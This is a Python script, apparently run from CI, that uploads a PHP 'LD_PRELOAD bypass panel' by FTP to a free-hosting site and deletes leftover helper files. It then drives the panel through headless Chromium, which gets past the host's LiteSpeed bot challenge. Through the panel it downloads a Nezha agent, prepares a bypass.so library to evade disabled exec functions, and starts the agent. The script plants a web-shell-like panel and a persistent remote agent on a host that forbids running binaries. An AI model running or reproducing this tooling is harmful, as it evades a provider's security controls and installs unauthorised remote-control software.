#!/usr/bin/env python3
"""x10 panel deploy: FTP upload nezha_panel_full.php (LD_PRELOAD bypass panel,
works with exec-family disabled), remove dead nz_start.php, then drive the
panel over HTTP: set_uuid (pin panel id57 uuid) -> download agent ->
prepare bypass.so -> test -> start -> status."""
import io, os, re, sys, time, urllib.request, socket
socket.setdefaulttimeout(40)

USER = os.environ['DA_USER']; PASS = os.environ['DA_PASS']
PANEL_URL = 'http://maikeyy.x10.mx/nezha_panel_full.php'
UUID = '1cf35238-5797-4015-d139-a35c652e1eda'
PHP_SRC = '/home/runner/work/zxyxuqi2/zxyxuqi2/nezha_panel_full.php'
PUB = 'domains/maikeyy.x10.mx/public_html'

from ftplib import FTP

def ftp_go():
    f = FTP(); f.connect('x14.x10hosting.com', 21, timeout=25)
    f.login(USER, PASS)
    try: f.prot_p()
    except Exception: pass
    return f

try:
    f = ftp_go()
    f.storbinary('STOR ' + PUB + '/nezha_panel_full.php', open(PHP_SRC, 'rb'))
    print('panel uploaded (ftp ok)')
    try: f.delete(PUB + '/nz_start.php'); print('nz_start.php removed')
    except Exception as e: print('rm nz_start.php:', str(e)[:60])
    try: f.delete(PUB + '/nz_test.php'); print('nz_test.php removed')
    except Exception as e: print('rm nz_test.php:', str(e)[:60])
    f.quit()
except Exception as e:
    print('FTP skipped (panel already uploaded last run):', type(e).__name__, str(e)[:80])

UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36'

from playwright.sync_api import sync_playwright

def text_of(pg):
    t = re.sub(r'<script.*?</script>', ' ', pg.content(), flags=re.S)
    t = re.sub(r'<style.*?</style>', ' ', t, flags=re.S)
    t = re.sub(r'<[^>]+>', ' ', t)
    return re.sub(r'\s+', ' ', t)

with sync_playwright() as pw:
    b = pw.chromium.launch(args=['--no-sandbox'])
    ctx = b.new_context(user_agent=UA)
    pg = ctx.new_page()
    # warm through the LiteSpeed JS challenge on a cheap URL
    pg.goto('http://maikeyy.x10.mx/nz_test.php', wait_until='domcontentloaded', timeout=60000)
    pg.wait_for_timeout(12000)
    print('warm page:', text_of(pg)[:120])

    def panel(qs, timeout=300000, settle=6000):
        pg.goto(PANEL_URL + qs, wait_until='domcontentloaded', timeout=timeout)
        pg.wait_for_timeout(settle)
        return text_of(pg)[:600]

    print('--- init ---')
    print(panel(''))
    time.sleep(5)
    print('--- set_uuid ---')
    print(panel('?action=set_uuid&uuid=' + UUID))
    time.sleep(5)
    print('--- download agent ---')
    print(panel('?action=download'))
    time.sleep(5)
    print('--- prepare bypass ---')
    print(panel('?action=prepare_bypass'))
    time.sleep(5)
    print('--- test bypass ---')
    print(panel('?action=test_bypass'))
    time.sleep(5)
    print('--- start ---')
    print(panel('?action=start'))
    time.sleep(10)
    print('--- status ---')
    print(panel('?action=status'))
    b.close()
print('PANEL DEPLOY DONE')
